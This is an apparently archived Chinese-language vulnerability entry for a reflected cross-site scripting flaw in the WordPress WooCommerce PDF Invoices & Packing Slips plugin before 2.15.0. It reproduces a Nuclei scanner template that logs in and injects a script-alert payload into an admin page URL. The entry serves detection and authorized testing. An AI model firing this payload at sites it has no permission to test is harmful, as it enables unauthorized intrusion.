---
title: 'woocommerce-pdf-invoices-xss: WordPress WooCommerce PDF Invoices & Packing Slips <2.15.0 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WordPress WooCommerce PDF Invoices & Packing Slips
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/woocommerce-pdf-invoices-xss.yaml
biupoc_url: https://poc.biu.life/ti/mKi8tMuVJuavuwJOrMFoY8UsX6ImtNDGM68GG6AV3R6nJK70rc-LalhKv697b97amS7MgBVW7kj0AWr8gzPCKnfMlnB4Ujw6M945jrRIdyib16HruRczeY9YM7UP3syk3cef_NX4dCDlhi85hUqXt4-ehqqTWBpyOw
references:
- https://wpscan.com/vulnerability/bc05dde0-98a2-46e3-b2c8-7bdc8c32394b/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/woocommerce-pdf-invoices-packing-slips/woocommerce-pdf-invoices-packing-slips-2150-reflected-cross-site-scripting
- https://patchstack.com/database/wordpress/plugin/woocommerce-pdf-invoices-packing-slips/vulnerability/wordpress-woocommerce-pdf-invoices-packing-slips-plugin-2-15-0-reflected-cross-site-scripting-xss-vulnerability
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/woocommerce-pdf-invoices-packing-slips
- https://solidwp.com/blog/wordpress-vulnerability-report-june-15-2022/
- https://wpscan.com/plugin/woocommerce-pdf-invoices-packing-slips/
---

# woocommerce-pdf-invoices-xss: WordPress WooCommerce PDF Invoices & Packing Slips <2.15.0 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mKi8tMuVJuavuwJOrMFoY8UsX6ImtNDGM68GG6AV3R6nJK70rc-LalhKv697b97amS7MgBVW7kj0AWr8gzPCKnfMlnB4Ujw6M945jrRIdyib16HruRczeY9YM7UP3syk3cef_NX4dCDlhi85hUqXt4-ehqqTWBpyOw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress WooCommerce PDF Invoices & Packing Slips
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress WooCommerce PDF Invoices & Packing Slips 2.15.0 does not escape some URLs before outputting them in attributes, leading to reflected cross-site scripting.

## PoC

```yaml
id: woocommerce-pdf-invoices-xss

info:
  name: WordPress WooCommerce PDF Invoices & Packing Slips <2.15.0 - Cross-Site Scripting
  author: Akincibor
  severity: medium
  description: WordPress WooCommerce PDF Invoices & Packing Slips 2.15.0 does not escape some URLs before outputting them in attributes, leading to reflected cross-site scripting.
  reference:
    - https://wpscan.com/vulnerability/bc05dde0-98a2-46e3-b2c8-7bdc8c32394b
    - https://wordpress.org/plugins/woocommerce-pdf-invoices-packing-slips/
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 5.4
    cwe-id: CWE-80
  metadata:
    max-request: 2
  tags: xss,wp,wordpress,woocommerce,authenticated,wpscan,wp-plugin,vuln

http:
  - raw:
      - |
        POST /wp-login.php HTTP/1.1
        Host: {{Hostname}}
        Origin: {{RootURL}}
        Content-Type: application/x-www-form-urlencoded
        Cookie: wordpress_test_cookie=WP%20Cookie%20check

        log={{username}}&pwd={{password}}&wp-submit=Log+In&testcookie=1
      - |
        GET /wp-admin/admin.php?page=wpo_wcpdf_options_page&tab=documents&section=invoice&"><script>alert(document.domain)</script> HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "><script>alert(document.domain)</script>"
          - "WooCommerce PDF Invoices"
        condition: and

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 490a00463044022004c2976329565fb844043156452fb164eda27f174065440063e82e68acd4d1ca022025f13ac5f3eb25993e94e5b9ca13041b192ffdb1218ac532f673787e8cdab3a3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_woocommerce-pdf-invoices-xss-wordpress-woocommerce-pdf-invoices-packing-slips-2-15-0-cross.yaml`](../../pocs/2025/2025_woocommerce-pdf-invoices-xss-wordpress-woocommerce-pdf-invoices-packing-slips-2-15-0-cross.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/woocommerce-pdf-invoices-xss.yaml
- https://wpscan.com/vulnerability/bc05dde0-98a2-46e3-b2c8-7bdc8c32394b/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/woocommerce-pdf-invoices-packing-slips/woocommerce-pdf-invoices-packing-slips-2150-reflected-cross-site-scripting
- https://patchstack.com/database/wordpress/plugin/woocommerce-pdf-invoices-packing-slips/vulnerability/wordpress-woocommerce-pdf-invoices-packing-slips-plugin-2-15-0-reflected-cross-site-scripting-xss-vulnerability
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/woocommerce-pdf-invoices-packing-slips
- https://solidwp.com/blog/wordpress-vulnerability-report-june-15-2022/
- https://wpscan.com/plugin/woocommerce-pdf-invoices-packing-slips/
